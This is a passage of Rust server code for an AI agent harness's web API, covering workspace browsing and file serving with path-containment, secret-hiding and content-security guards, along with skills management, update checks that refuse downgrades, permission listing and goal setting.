        let filename = target
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("artifact")
            .replace(['"', '\r', '\n'], "_");
        return Ok((
            [
                (header::CONTENT_TYPE, "application/octet-stream".to_string()),
                (header::X_CONTENT_TYPE_OPTIONS, "nosniff".to_string()),
                (
                    header::CONTENT_DISPOSITION,
                    format!("attachment; filename=\"{filename}\""),
                ),
                (
                    header::CONTENT_SECURITY_POLICY,
                    "default-src 'none'; sandbox".to_string(),
                ),
            ],
            bytes,
        )
            .into_response());
    }
    Ok((
        [
            (header::CONTENT_TYPE, mime.to_string()),
            (header::X_CONTENT_TYPE_OPTIONS, "nosniff".to_string()),
            (
                header::CONTENT_SECURITY_POLICY,
                "default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'; sandbox"
                    .to_string(),
            ),
        ],
        bytes,
    )
        .into_response())
}

#[derive(Deserialize, Default)]
pub struct WorkspaceTreeQuery {
    pub path: Option<String>,
    pub depth: Option<usize>,
    pub session_id: Option<String>,
}

#[derive(Serialize)]
pub struct WorkspaceTreeNode {
    pub name: String,
    pub path: String,
    pub is_dir: bool,
    pub size_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub children: Option<Vec<WorkspaceTreeNode>>,
}

#[derive(Serialize)]
pub struct WorkspaceTreeResponse {
    pub root: String,
    pub relative_path: String,
    pub truncated: bool,
    pub entries: Vec<WorkspaceTreeNode>,
}

fn should_skip_workspace_dir(name: &str) -> bool {
    matches!(name, "target" | ".git" | "node_modules")
}

async fn read_workspace_dir_recursive(
    dir: &FsPath,
    rel_prefix: &str,
    depth_remaining: usize,
    total_count: &mut usize,
    truncated: &mut bool,
) -> Vec<WorkspaceTreeNode> {
    if depth_remaining == 0 || *total_count >= MAX_WORKSPACE_TREE_ENTRIES {
        if *total_count >= MAX_WORKSPACE_TREE_ENTRIES {
            *truncated = true;
        }
        return Vec::new();
    }

    let Ok(mut rd) = tokio::fs::read_dir(dir).await else {
        return Vec::new();
    };

    struct RawEntry {
        name: String,
        abs_path: PathBuf,
        is_dir: bool,
        size_bytes: Option<u64>,
    }

    let mut raw_entries = Vec::new();
    while let Ok(Some(entry)) = rd.next_entry().await {
        let Ok(ft) = entry.file_type().await else {
            continue;
        };
        if ft.is_symlink() {
            continue;
        }
        let name = entry.file_name().to_string_lossy().to_string();
        let is_dir = ft.is_dir();
        // The harness's own DB/key must never be listed by the explorer: they
        // live inside the sandbox on a default install and are the credential
        // that decrypts every stored API key.
        if is_sensitive_entry(&name) {
            continue;
        }
        if is_dir && should_skip_workspace_dir(&name) {
            continue;
        }
        let size_bytes = if is_dir {
            None
        } else {
            entry.metadata().await.ok().map(|m| m.len())
        };
        raw_entries.push(RawEntry {
            name,
            abs_path: entry.path(),
            is_dir,
            size_bytes,
        });
    }

    raw_entries.sort_by(|a, b| match (a.is_dir, b.is_dir) {
        (true, false) => std::cmp::Ordering::Less,
        (false, true) => std::cmp::Ordering::Greater,
        _ => a.name.to_lowercase().cmp(&b.name.to_lowercase()),
    });

    let mut nodes = Vec::new();
    for item in raw_entries {
        if *total_count >= MAX_WORKSPACE_TREE_ENTRIES {
            *truncated = true;
            break;
        }
        *total_count += 1;

        let rel_path = if rel_prefix.is_empty() {
            item.name.clone()
        } else {
            format!("{}/{}", rel_prefix, item.name)
        };

        let children = if item.is_dir && depth_remaining > 1 {
            Some(
                Box::pin(read_workspace_dir_recursive(
                    &item.abs_path,
                    &rel_path,
                    depth_remaining - 1,
                    total_count,
                    truncated,
                ))
                .await,
            )
        } else {
            None
        };

        nodes.push(WorkspaceTreeNode {
            name: item.name,
            path: rel_path,
            is_dir: item.is_dir,
            size_bytes: item.size_bytes,
            children,
        });
    }

    nodes
}

pub async fn get_workspace_tree(
    State(state): State<AppState>,
    Query(query): Query<WorkspaceTreeQuery>,
) -> Result<Json<WorkspaceTreeResponse>, ApiError> {
    let sandbox = resolve_browsing_root(&state, query.session_id.as_deref()).await;
    let canonical_sandbox = tokio::fs::canonicalize(&sandbox)
        .await
        .map_err(|_| (StatusCode::NOT_FOUND, "Workspace sandbox does not exist".to_string()))?;

    let (target_dir, rel_prefix) = match query.path.as_deref().map(str::trim) {
        Some(p) if !p.is_empty() && p != "." => {
            let rel = normalize_relative_path(p)?;
            let target = resolve_contained_path(&canonical_sandbox, &rel).await?;
            let rel_str = rel.to_string_lossy().replace('\\', "/");
            (target, rel_str)
        }
        _ => (canonical_sandbox.clone(), String::new()),
    };

    if !target_dir.is_dir() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Target path is not a directory".to_string())));
    }

    let max_depth = query.depth.unwrap_or(3).clamp(1, 5);
    let mut total_count = 0usize;
    let mut truncated = false;

    let entries = read_workspace_dir_recursive(
        &target_dir,
        &rel_prefix,
        max_depth,
        &mut total_count,
        &mut truncated,
    )
    .await;

    let root_display = canonical_sandbox.display().to_string();
    let clean_root = root_display
        .strip_prefix(r"\\?\")
        .unwrap_or(&root_display)
        .to_string();

    Ok(Json(WorkspaceTreeResponse {
        root: clean_root,
        relative_path: rel_prefix,
        truncated,
        entries,
    }))
}

#[derive(Deserialize)]
pub struct WorkspaceGithubLinkQuery {
    /// `repo` (the whole repository), `file` (needs `path`), `branch`, or
    /// `pull_request` (needs `number`).
    pub kind: Option<String>,
    /// Path of the file to link, relative to the workspace root.
    pub path: Option<String>,
    pub line: Option<i64>,
    pub end_line: Option<i64>,
    pub branch: Option<String>,
    pub number: Option<i64>,
    pub session_id: Option<String>,
}

/// `GET /api/workspace/github-link` - the `github_link` tool over HTTP, so the
/// workspace file viewer can offer "Copy GitHub link" without the agent.
///
/// It answers 404 with a plain-language message when the workspace is not a git
/// checkout or has no GitHub remote: that is a normal state for a scratch
/// folder, and the UI shows the reason instead of a dead button.
pub async fn get_workspace_github_link(
    State(state): State<AppState>,
    Query(query): Query<WorkspaceGithubLinkQuery>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let plugin = crate::plugins::github_link::GithubLinkPlugin;
    let sandbox = resolve_browsing_root(&state, query.session_id.as_deref()).await;

    let mut args = serde_json::Map::new();
    args.insert(
        "kind".to_string(),
        serde_json::Value::String(
            query
                .kind
                .clone()
                .unwrap_or_else(|| "file".to_string())
                .trim()
                .to_string(),
        ),
    );
    if let Some(p) = query.path.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        // Keep the workspace-relative form the plugin expects: an absolute path
        // would be re-joined and only still work by accident.
        args.insert("path".to_string(), serde_json::Value::String(p.to_string()));
    }
    if let Some(l) = query.line {
        args.insert("line".to_string(), serde_json::json!(l));
    }
    if let Some(l) = query.end_line {
        args.insert("end_line".to_string(), serde_json::json!(l));
    }
    if let Some(b) = query.branch.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        args.insert("branch".to_string(), serde_json::Value::String(b.to_string()));
    }
    if let Some(n) = query.number {
        args.insert("number".to_string(), serde_json::json!(n));
    }

    let raw = plugin
        .execute(serde_json::Value::Object(args), &sandbox)
        .await
        .map_err(|e| ApiError::from((StatusCode::NOT_FOUND, e)))?;
    let parsed: serde_json::Value = serde_json::from_str(&raw)
        .unwrap_or_else(|_| serde_json::json!({ "url": raw.trim() }));
    Ok(Json(parsed))
}

#[derive(Deserialize)]
pub struct WorkspaceFileQuery {
    pub path: String,
    pub session_id: Option<String>,
    /// `raw=1` answers with the file's bytes and a content type instead of the
    /// JSON envelope, for the sidebar's media previews (`<img>`, `<audio>`,
    /// `<video>`, PDF frames). Every guard below runs first, so the JSON mode
    /// being safe is the same fact as the raw mode being safe.
    pub raw: Option<String>,
}

/// Ceilings on the numeric config surface.
///
/// `max_iterations: 0` is the shipped default and means "no step ceiling", so
/// the clamp is only about absurd values: a client-posts-4-billion arm-loop, not
/// the default. The context window is bounded by the largest any provider
/// reports (a little over 1M today), and the rest are sanity rails on counts
/// that would otherwise make a session unusable rather than wrong.
const MAX_ITERATIONS_CEILING: usize = 100_000;
const MAX_CONTEXT_TOKENS_CEILING: usize = 2_000_000;
const MIN_CONTEXT_TOKENS: usize = 4_096;
const MAX_PRESERVE_RECENT_MESSAGES: usize = 64;

/// `GET /api/link/preview?url=...` - fetch a page server-side and return its
/// readable text for the inspector pane.
///
/// The host policy (http/https only, no loopback/link-local/private unless the
/// operator opted in, bounded and re-validated redirects) lives in
/// `link_preview`, which shares it with the `web_fetch` tool. Failures are data
/// with an `error`, not an HTTP status, so the pane can explain itself.
pub async fn get_link_preview(
    Query(query): Query<LinkPreviewQuery>,
) -> Result<Json<crate::web::link_preview::LinkPreview>, ApiError> {
    let preview = crate::web::link_preview::fetch_link_preview(&query.url).await;
    Ok(Json(preview))
}

#[derive(Deserialize)]
pub struct LinkPreviewQuery {
    pub url: String,
}

#[derive(Serialize)]
pub struct WorkspaceFileResponse {
    pub path: String,
    pub name: String,
    pub size_bytes: u64,
    pub truncated: bool,
    pub is_binary: bool,
    pub language: String,
    pub content: String,
}

pub async fn get_workspace_file(
    State(state): State<AppState>,
    Query(query): Query<WorkspaceFileQuery>,
) -> Result<Response, ApiError> {
    let rel = normalize_relative_path(&query.path)?;
    let sandbox = resolve_browsing_root(&state, query.session_id.as_deref()).await;
    let target = resolve_contained_path(&sandbox, &rel).await?;

    // Never hand the AES master key (or the encrypted credential DB) to a client:
    // anything that can read them can decrypt every stored provider key.
    let requested_name = target
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    if is_sensitive_entry(&requested_name) {
        return Err(ApiError::from((            StatusCode::FORBIDDEN,
            "This file is a harness secret and cannot be opened from the workspace explorer."
                .to_string(),)));
    }

    let meta = tokio::fs::metadata(&target)
        .await
        .map_err(|_| (StatusCode::NOT_FOUND, "File not found".to_string()))?;
    if !meta.is_file() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Target path is not a file".to_string())));
    }

    let size_bytes = meta.len();
    let file = tokio::fs::File::open(&target)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to open file: {}", e)))?;

    let mut buf = Vec::with_capacity((size_bytes as usize).min(MAX_WORKSPACE_FILE_BYTES + 1));
    let mut reader = file.take((MAX_WORKSPACE_FILE_BYTES + 1) as u64);
    reader
        .read_to_end(&mut buf)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to read file: {}", e)))?;

    let truncated = buf.len() > MAX_WORKSPACE_FILE_BYTES;
    if truncated {
        buf.truncate(MAX_WORKSPACE_FILE_BYTES);
    }

    let is_binary = buf.iter().take(8192).any(|&b| b == 0);
    let content = if is_binary {
        String::new()
    } else {
        String::from_utf8_lossy(&buf).into_owned()
    };

    // Raw mode: the bytes themselves, for the pane's `<img>`/`<audio>`/`<video>`/
    // PDF frame. Reached only after every guard above (path containment and the
    // secret-name check), so it cannot widen what is readable - it changes only
    // the shape of the answer for a file that was already answerable.
    if query.raw.as_deref() == Some("1") {
        let mime = content_type_for_path(&target);
        // Active content served inline on the app origin would run script with
        // full API access - the harness's own threat model is that any page on
        // this origin can read the credential-bearing config and drive tools.
        // This endpoint exists to feed `<img>`/`<audio>`/`<video>`/PDF frames,
        // so the types the pane actually renders keep their content type; the
        // types it never renders are forced to a download, exactly as
        // `get_artifact` does 100 lines above.
        let active_download_only = matches!(
            mime.split(';').next().unwrap_or(""),
            "text/html" | "application/xhtml+xml" | "text/xml" | "application/xml"
                | "application/javascript" | "text/javascript" | "text/css"
        );
        if active_download_only {
            let filename = target
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("workspace-file")
                .replace(['"', '\r', '\n'], "_");
            return Ok((
                [
                    (header::CONTENT_TYPE, "application/octet-stream".to_string()),
                    (header::X_CONTENT_TYPE_OPTIONS, "nosniff".to_string()),
                    (
                        header::CONTENT_DISPOSITION,
                        format!("attachment; filename=\"{filename}\""),
                    ),
                    (
                        header::CONTENT_SECURITY_POLICY,
                        "default-src 'none'; sandbox".to_string(),
                    ),
                ],
                buf,
            )
                .into_response());
        }
        // Everything else - images, audio, video, PDF, SVG, plain text - keeps
        // its content type so the pane can render it, and every one of them
        // carries a document CSP that blocks script and sandbox: the URL is
        // public even when the shipped client only ever uses it in an `<img>`.
        // No-store: these are workspace bytes over a local socket, and a cached
        // body is a body nobody needs to keep.
        let mut resp = Response::builder()
            .status(StatusCode::OK)
            .header(header::CONTENT_TYPE, mime)
            .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
            .header(header::CACHE_CONTROL, "no-store")
            .header(
                header::CONTENT_SECURITY_POLICY,
                "default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'; sandbox",
            );
        if truncated {
            resp = resp.header("x-harness-truncated", "1");
        }
        return Ok(resp
            .body(Body::from(buf))
            .unwrap_or_else(|_| Response::new(Body::empty())));
    }

    let name = target
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_string();
    let rel_str = rel.to_string_lossy().replace('\\', "/");
    let language = language_for_path(&target).to_string();

    Ok(Json(WorkspaceFileResponse {
        path: rel_str,
        name,
        size_bytes,
        truncated,
        is_binary,
        language,
        content,
    })
    .into_response())
}

// ============================================================================
// Customizations / Skills APIs
// ============================================================================

fn slugify_skill_name(raw: &str) -> Result<String, ApiError> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Skill name cannot be empty".to_string())));
    }
    let slug: String = trimmed
        .to_lowercase()
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                c
            } else {
                '-'
            }
        })
        .collect();
    let clean = slug.trim_matches('-').to_string();
    if clean.is_empty() || clean == "." || clean == ".." {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Invalid skill name".to_string())));
    }
    Ok(clean)
}

pub async fn list_skills(
    State(state): State<AppState>,
    Query(query): Query<SessionScopedQuery>,
) -> Json<Vec<SkillDefinition>> {
    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    let conf = state.config.read().await;
    Json(conf.discover_skills_in(&sandbox))
}

#[derive(Deserialize)]
pub struct SaveSkillRequest {
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub content: String,
    pub enabled: Option<bool>,
    #[serde(default)]
    pub triggers: Vec<String>,
    #[serde(default)]
    pub privileged: Option<bool>,
}

pub async fn save_skill(
    State(state): State<AppState>,
    Query(query): Query<SessionScopedQuery>,
    Json(payload): Json<SaveSkillRequest>,
) -> Result<Json<SkillDefinition>, ApiError> {
    let name = payload.name.trim().to_string();
    let slug = slugify_skill_name(&name)?;
    let description = payload.description.trim().to_string();
    let body = payload.content.replace("\r\n", "\n");
    let clean_triggers: Vec<String> = payload
        .triggers
        .into_iter()
        .map(|t| t.trim().to_ascii_lowercase())
        .filter(|t| !t.is_empty())
        .collect();
    let privileged = payload.privileged.unwrap_or_else(|| {
        crate::builtin_skills::BUILTIN_SKILLS
            .iter()
            .find(|b| b.name.eq_ignore_ascii_case(&slug))
            .map(|b| b.privileged)
            .unwrap_or(false)
    });

    // Write to the session's workspace (active project) when known, else sandbox_root,
    // matching `list_skills` discovery.
    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    let skills_dir = sandbox.join(".harness").join("skills");
    tokio::fs::create_dir_all(&skills_dir)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to create skills dir: {}", e)))?;

    let file_path = skills_dir.join(format!("{}.md", slug));
    let markdown = if body.trim_start().starts_with("---\n") {
        body.clone()
    } else {
        let mut fm = format!("---\nname: {}\ndescription: {}\n", name, description);
        if !clean_triggers.is_empty() {
            fm.push_str(&format!("triggers: [{}]\n", clean_triggers.join(", ")));
        }
        if privileged {
            fm.push_str("privileged: true\n");
        }
        fm.push_str("---\n\n");
        fm.push_str(&body);
        fm
    };

    tokio::fs::write(&file_path, markdown)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to write skill file: {}", e)))?;

    let enabled = {
        let mut conf = state.config.write().await;
        if let Some(flag) = payload.enabled {
            let norm = name.to_lowercase();
            conf.disabled_skills.retain(|s| s.to_lowercase() != norm);
            if !flag {
                conf.disabled_skills.push(name.clone());
            }
            flag
        } else {
            let norm = name.to_lowercase();
            !conf.disabled_skills.iter().any(|s| s.to_lowercase() == norm)
        }
    };

    // Persist `disabled_skills` changes; previously in-memory only.
    state.bump_config_revision().await;
    state.persist_config().await;

    Ok(Json(SkillDefinition {
        name,
        description,
        content: body,
        path: format!(".harness/skills/{}.md", slug),
        enabled,
        privileged,
        triggers: clean_triggers,
    }))
}

#[derive(Deserialize)]
pub struct ToggleSkillRequest {
    pub enabled: bool,
}

/// `POST /api/skills/:name/toggle` — toggle a skill's enabled state in config
/// without creating a shadow `.harness/skills/<slug>.md` file for built-ins.
pub async fn toggle_skill(
    State(state): State<AppState>,
    Path(name): Path<String>,
    Json(payload): Json<ToggleSkillRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let trimmed = name.trim();
    if trimmed.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Skill name cannot be empty".to_string())));
    }
    let norm = trimmed.to_lowercase();
    {
        let mut conf = state.config.write().await;
        conf.disabled_skills.retain(|s| s.to_lowercase() != norm);
        if !payload.enabled {
            conf.disabled_skills.push(trimmed.to_string());
        }
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    Ok(Json(serde_json::json!({
        "status": "ok",
        "name": trimmed,
        "enabled": payload.enabled,
    })))
}

#[derive(Deserialize)]
pub struct RouteSkillsRequest {
    pub prompt: String,
    #[serde(default)]
    pub session_id: Option<String>,
}

/// `POST /api/skills/route` — dry-run skill router for UI transparency and testing.
/// `selected` is what a live turn would OFFER as a hint (the model then reads
/// it via `read_skill` if it fits); `candidates` stays the unfiltered ranking.
pub async fn route_skills_dry_run(
    State(state): State<AppState>,
    Json(payload): Json<RouteSkillsRequest>,
) -> Json<serde_json::Value> {
    let sandbox = resolve_sandbox(&state, payload.session_id.as_deref()).await;
    let conf = state.config.read().await.clone();
    let settings = conf.skill_router_settings();
    let routable: Vec<crate::skill_router::RoutableSkill> = conf
        .discover_skills_in(&sandbox)
        .into_iter()
        .filter(|s| s.enabled && !s.privileged)
        .map(|s| {
            crate::skill_router::RoutableSkill::from_definition_merged(
                &s,
                crate::builtin_skills::BUILTIN_SKILLS,
            )
        })
        .collect();
    let (mut selected, candidates) =
        crate::skill_router::route_skills_detailed(&payload.prompt, &routable, settings);
    // Same filter the live router applies (state.rs): only a skill whose
    // body names a tool is offered. The dry run must not promise a hint a
    // real turn would never make.
    selected.retain(|m| {
        !m.tool_hints.is_empty() || !crate::plugins::tool_names_referenced_in(&m.content).is_empty()
    });
    let to_json = |m: &crate::skill_router::SkillMatch| {
        serde_json::json!({
            "name": m.name,
            "path": m.path,
            "description": m.description,
            "confidence": m.confidence,
            "confidence_pct": (m.confidence * 100.0).round() as u32,
            "score": m.score,
            "matched_terms": m.matched_terms,
            "tool_hints": m.tool_hints,
        })
    };
    Json(serde_json::json!({
        "auto_skill_router": conf.auto_skill_router,
        "min_confidence": settings.min_confidence,
        "max_skills": settings.max_skills,
        "selected": selected.iter().map(to_json).collect::<Vec<_>>(),
        "candidates": candidates.iter().take(6).map(to_json).collect::<Vec<_>>(),
    }))
}

pub async fn delete_skill(
    State(state): State<AppState>,
    Path(name): Path<String>,
    Query(query): Query<SessionScopedQuery>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let slug = slugify_skill_name(&name)?;
    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    let file_path = sandbox.join(".harness").join("skills").join(format!("{}.md", slug));

    if !file_path.is_file() {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Skill file not found".to_string())));
    }

    tokio::fs::remove_file(&file_path)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to delete skill: {}", e)))?;

    {
        let mut conf = state.config.write().await;
        let norm = name.trim().to_lowercase();
        conf.disabled_skills
            .retain(|s| s.to_lowercase() != norm && s.to_lowercase() != slug);
    }

    state.bump_config_revision().await;
    state.persist_config().await;

    Ok(Json(serde_json::json!({ "status": "deleted", "name": name })))
}


/// `POST /api/db/optimize` â€” checkpoint WAL, ANALYZE, PRAGMA optimize, VACUUM.
pub async fn db_optimize(
    State(state): State<AppState>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let db = state
        .db
        .clone()
        .ok_or_else(|| (StatusCode::SERVICE_UNAVAILABLE, "No database in server-only mode".to_string()))?;
    // Run the blocking maintenance off the async worker threads.
    tokio::task::spawn_blocking(move || db.optimize())
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("join error: {e}")))?
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, e))?;
    Ok(Json(serde_json::json!({ "status": "optimized" })))
}

// ============================================================================
// Auto-update (GitHub Releases)
// ============================================================================

/// `GET /api/update/check` - compare the running version with the latest release.
///
/// The outcome is also recorded in the shared status so the UI reflects it.
pub async fn check_update(
    State(state): State<AppState>,
) -> Result<Json<crate::updater::UpdateInfo>, ApiError> {
    let (repo, pin) = {
        let conf = state.config.read().await;
        (conf.update_repo.clone(), conf.update_pin_version.clone())
    };
    let info = crate::updater::check_pinned(&repo, env!("CARGO_PKG_VERSION"), &pin)
        .await
        .map_err(|e| (StatusCode::BAD_GATEWAY, e.to_string()))?;
    state
        .set_update_status(|s| {
            s.current_version = info.current_version.clone();
            if info.available {
                s.progress_phase(
                    crate::updater::UpdatePhase::Available,
                    if info.pinned {
                        format!("v{} available (pinned)", info.latest_version)
                    } else {
                        format!("v{} available", info.latest_version)
                    },
                );
                s.target_version = info.latest_version.clone();
                s.html_url = info.html_url.clone();
                s.notes = info.notes.clone();
            } else {
                s.phase = crate::updater::UpdatePhase::UpToDate;
                s.target_version = info.current_version.clone();
                s.message = if info.pinned {
                    format!("Pinned to v{}", info.latest_version)
                } else {
                    "Up to date".into()
                };
                s.error = None;
                s.percent = None;
                s.downloaded_bytes = 0;
                s.total_bytes = 0;
                s.touch();
            }
        })
        .await;
    Ok(Json(info))
}

/// `GET /api/update/status` - live progress of the update pipeline.
pub async fn update_status_handler(State(state): State<AppState>) -> Json<crate::updater::UpdateStatus> {
    Json(state.update_status().await)
}

/// `POST /api/update/apply` - download (with progress), verify, install, restart.
///
/// Explicit user action, so it never depends on `auto_update_apply`.
pub async fn apply_update(
    State(state): State<AppState>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let (repo, pin) = {
        let conf = state.config.read().await;
        (conf.update_repo.clone(), conf.update_pin_version.clone())
    };
    let info = crate::updater::check_pinned(&repo, env!("CARGO_PKG_VERSION"), &pin)
        .await
        .map_err(|e| (StatusCode::BAD_GATEWAY, e.to_string()))?;
    if !info.available {
        return Ok(Json(serde_json::json!({
            "status": "up-to-date",
            "version": info.current_version,
            "pinned": info.pinned,
        })));
    }

    // A DOWNGRADE is refused here. `updater::available` is true for any pinned
    // release that differs from the running build, including an older one, so
    // `POST /api/update/apply` used to install either direction: proved live in
    // round 11 - two unauthenticated requests replaced the operator's executable
    // on disk, killed the process and relaunched it, moving 1.1.4 -> 1.1.5 and
    // back again with no confirmation and no rollback affordance.
    //
    // A downgrade is how you get the older binary's missing security fixes back
    // (the shipped v1.1.5 asset lacks the pin guard this round fixed), so it is
    // the one direction that must never be the answer to a bare request.
    if crate::updater::is_downgrade(&info.latest_version, &info.current_version) {
        return Err(ApiError::from((
            StatusCode::FORBIDDEN,
            format!(
                "Refusing to downgrade from v{} to v{}: an older release reinstates \
                 vulnerabilities fixed since. Pin a newer version, or run the binary \
                 directly to install deliberately.",
                info.current_version, info.latest_version
            ),
        )));
    }

    let latest = info.latest_version.clone();
    let from = info.current_version.clone();
    let st = std::sync::Arc::new(state.clone());
    tokio::spawn(async move {
        if let Err(e) = crate::auto_update::install(&st, &info).await {
            st.set_update_status(|s| s.fail(e)).await;
        }
    });
    Ok(Json(serde_json::json!({
        "status": "updating",
        "from": from,
        "to": latest
    })))
}

/// `GET /api/permissions` - the outstanding permission prompts.
///
/// The approval path is the most safety-critical flow in the product and had no
/// way to be observed: the prompts live in memory, unknown ids 404, and nothing
/// enumerated the live ones. Without this, an operator (or an automated e2e run)
/// cannot tell whether an agent is blocked waiting for a human, which is exactly
/// what a harness must never hide.
pub async fn list_pending_permissions(State(state): State<AppState>) -> Json<serde_json::Value> {
    let pending = state.pending_permission_snapshots().await;
    Json(serde_json::json!({ "pending": pending }))
}

/// `GET /api/security/status` - non-sensitive summary of the security posture.
pub async fn security_status(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    Json(serde_json::json!({
        "auth_enabled": !conf.auth_token.trim().is_empty()
            || std::env::var("HARNESS_AUTH_TOKEN").map(|v| !v.trim().is_empty()).unwrap_or(false),
        "bind_host": conf.host,
        "loopback_only": crate::web::security::is_loopback_bind(&conf.host),
        "secrets_encrypted": state.db.is_some(),
        "cors": "same-origin",
        "version": env!("CARGO_PKG_VERSION"),
        // The three operator-owned security surfaces were invisible here, so an
        // operator had to read the raw config to learn the posture - and on a
        // headless execution server there is no UI at all. Report all of them.
        "permission_mode": conf.permissions.mode.as_str(),
        "privileged_shell": conf.allow_privileged_shell,
        "update_pin_version": conf.update_pin_version.clone(),
        "remote_root_allowlist": conf.remote_root_allowlist.clone(),
        "max_active_subagents": conf.max_active_subagents,
        // Whether a model call can actually be made. The client cannot work this
        // out itself: every config response redacts stored keys to
        // `__harness_redacted__`, so deriving readiness locally treated every
        // configured install as "no key" and disabled its own composer.
        "provider_configured": crate::config::has_usable_provider(&conf),
    }))
}

#[derive(Deserialize)]
pub struct PrivilegedShellRequest {
    pub enabled: bool,
}

#[derive(Deserialize)]
pub struct RotateTokenRequest {
    pub token: String,
}

/// The standing objective, read and written as its own resource.
///
/// The goal is a CONFIG field, so it used to be reachable only through
/// `POST /api/config` - a whole-config snapshot, which is the wrong shape for a
/// single sentence and the exact shape the redaction trap taught us to avoid - or
/// through a `/goal` slash command, which needs a model turn to say one word. An
/// operator who wants to read or change the objective on the machine that holds it
/// should not have to run an agent to do it. Hence these three.
#[derive(Deserialize, Default)]
pub struct SetGoalRequest {
    /// The objective. Empty clears it.
    #[serde(default)]
    pub goal: String,
    #[serde(default)]
    pub action: Option<String>,
    #[serde(default)]
    pub reason: Option<String>,
    /// The conversation the goal is being set FOR, when the caller is one. The
    /// goal bar is not a conversation, so it omits this.
    #[serde(default)]
    pub session_id: Option<String>,
}

/// `GET /api/goal` - the standing objective, status, note, and boot-interrupted sessions.
pub async fn get_goal(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    let goal = conf.goal.trim().to_string();
    let status = if goal.is_empty() {
        if conf.goal_status == "completed" { "completed" } else { "none" }
    } else if conf.goal_status.trim().is_empty() {
        "active"
    } else {
        conf.goal_status.trim()
    };
    let interrupted = state.interrupted_on_boot.read().await.clone();
    Json(serde_json::json!({
        "goal": goal,
        "status": status,
        "note": conf.goal_note,
        "session_id": conf.goal_session_id,
        "set": !goal.is_empty(),
        "interrupted_sessions": interrupted,
    }))
}

/// `POST /api/goal` - set, pause, resume, complete, or clear the objective.
pub async fn set_goal(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<SetGoalRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let goal = payload.goal.trim().to_string();
    const MAX_GOAL_CHARS: usize = 2_000;
    if goal.chars().count() > MAX_GOAL_CHARS {
        return Err(ApiError::from((
            StatusCode::BAD_REQUEST,
            format!(
                "A goal is at most {MAX_GOAL_CHARS} characters; this one is {}.",
                goal.chars().count()
            ),
        )));
    }
    let action = payload
        .action
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_ascii_lowercase);
    let reason = payload.reason.as_deref().map(str::trim).unwrap_or("").to_string();
    // Who the goal will belong to. The goal bar is not a conversation, so a
    // bar-set goal has no owner, and an ownerless goal is actionable by any
    // conversation (`apply_goal_directive`'s documented bar semantics). An id
    // that is not a live session is treated as no owner too: stamping a dead
    // id is exactly the lockout this wave exists to fix.
    let owner = match payload
        .session_id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        Some(id) if state.sessions.read().await.contains_key(id) => id.to_string(),
        _ => String::new(),
    };

    let (saved_goal, saved_status, saved_note) = {
        let mut conf = state.config.write().await;
        match action.as_deref() {
            Some("pause") => {
                if !conf.goal.trim().is_empty() {
                    conf.goal_status = "paused".to_string();
                    conf.goal_note = if reason.is_empty() {
                        "Paused awaiting user action.".to_string()
                    } else {
                        reason
                    };
                }
            }
            Some("resume") => {
                if !conf.goal.trim().is_empty() {
                    conf.goal_status = "active".to_string();
                    conf.goal_note.clear();
                }
            }
            Some("complete") => {
                conf.goal.clear();
                conf.goal_status = "completed".to_string();
                conf.goal_note = reason;
                conf.goal_session_id.clear();
            }
            Some("clear") => {
                conf.goal.clear();
                conf.goal_status.clear();
                conf.goal_note.clear();
                conf.goal_session_id.clear();
            }
            _ => {
                conf.goal = goal.clone();
                if goal.is_empty() {
                    conf.goal_status.clear();
                    conf.goal_note.clear();
                    conf.goal_session_id.clear();
                } else {
                    conf.goal_status = "active".to_string();
                    conf.goal_note.clear();
                    // Re-stamp the ownership on every set, the same write
                    // `apply_goal_directive`'s set branch makes. The bar used
                    // to leave the old `goal_session_id` in place, so a goal
                    // set after its owner's conversation was deleted inherited
                    // the dead id - and was then as un-pausable and
                    // un-completable as the goal it replaced.
                    conf.goal_session_id = owner.clone();
                }
            }
        }
        (conf.goal.clone(), conf.goal_status.clone(), conf.goal_note.clone())
    };
    state.bump_config_revision().await;
